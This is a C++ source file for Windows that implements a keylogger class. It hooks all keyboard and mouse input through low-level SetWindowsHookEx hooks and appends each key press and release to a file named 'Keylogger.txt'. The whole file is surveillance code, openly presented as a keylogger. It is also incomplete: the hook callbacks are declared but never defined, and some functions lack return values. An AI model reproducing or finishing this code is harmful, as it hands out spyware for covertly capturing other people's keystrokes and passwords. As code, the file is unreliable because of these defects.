#include <iostream>
#include <fstream>

#include <Windows.h>

#include <vector>
#include <string>


#define DEBUG 1
#define DEFAULT_LOGGER_FILENAME "Keylogger.txt"

/*  !!!
    Callback definition functions, 
    These functions will handle the keys/mouse information
*/
LRESULT CALLBACK LoggerKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);

LRESULT CALLBACK LoggerMouseProc(int nCode, WPARAM wParam, LPARAM lParam);

typedef enum logtype {all = 0, keyboard_only, mouse_only };

class keylogger {
    private:
        std::fstream logFile;
        HHOOK keyboardHookHandle;
        HHOOK mouseHookHandle;
        void openKeyLogFile(std::string fileName);
        void logKey(std::string keyInfo, BOOL Press);
        void closeKeyLogFile();
    public:
        INT8 startKeylogger(std::string fileName, logtype logDevice);
        INT8 stopKeylogger();
};

void keylogger::openKeyLogFile(std::string fileName){
    this->logFile = std::fstream(fileName, std::fstream::in | std::fstream::out | std::fstream::app);
}

void keylogger::logKey(std::string keyInfo, BOOL Press){

#if DEBUG
    std::cout << "[" + keyInfo + ( Press==0 ? "-Up":"-Dn") + "]" << std::endl;
#endif

    this->logFile << "[" + keyInfo + (Press==0?"-Up":"-Dn") + "]";
}

void keylogger::closeKeyLogFile(){
    this->logFile.close();
}

INT8 keylogger::startKeylogger(std::string fileName, logtype logDevice){
        if (fileName.length() == 0){
#if DEBUG
            std::cout << "Filename not provided, changed to : " << DEFAULT_LOGGER_FILENAME << std::endl;
#endif
            fileName = DEFAULT_LOGGER_FILENAME;
        }
        this->openKeyLogFile(fileName);

        if (logDevice == logtype::keyboard_only || logDevice == logtype::all)
        {
            keyboardHookHandle = SetWindowsHookEx( WH_KEYBOARD_LL,  LoggerKeyboardProc, NULL, 0);
            if (keyboardHookHandle == NULL )
            {
#if DEBUG
                std::cout << "Keyboard Hook Failed with NULL" << std::endl;
#endif
                return -1;
            } 
#if DEBUG
                std::cout << "Keyboard Hook Success" << std::endl;
#endif
        }
        if (logDevice == logtype::mouse_only || logDevice == logtype::all)
        {
            this->mouseHookHandle = SetWindowsHookEx(WH_MOUSE_LL, LoggerMouseProc, NULL, 0);
            if (this->mouseHookHandle == NULL )
            {
#if DEBUG
                std::cout << "Mouse Hook Failed with NULL" << std::endl;
#endif
                return -1;
            } 
#if DEBUG
        std::cout << "Mouse Hook Success" << std::endl;
#endif
        }        
}

INT8 keylogger::stopKeylogger(){
    if (keyboardHookHandle != NULL)
    {
        UnhookWindowsHookEx(keyboardHookHandle);
    }
    
    if (mouseHookHandle != NULL)
    {
       UnhookWindowsHookEx(mouseHookHandle);
    }

    this->closeKeyLogFile();
}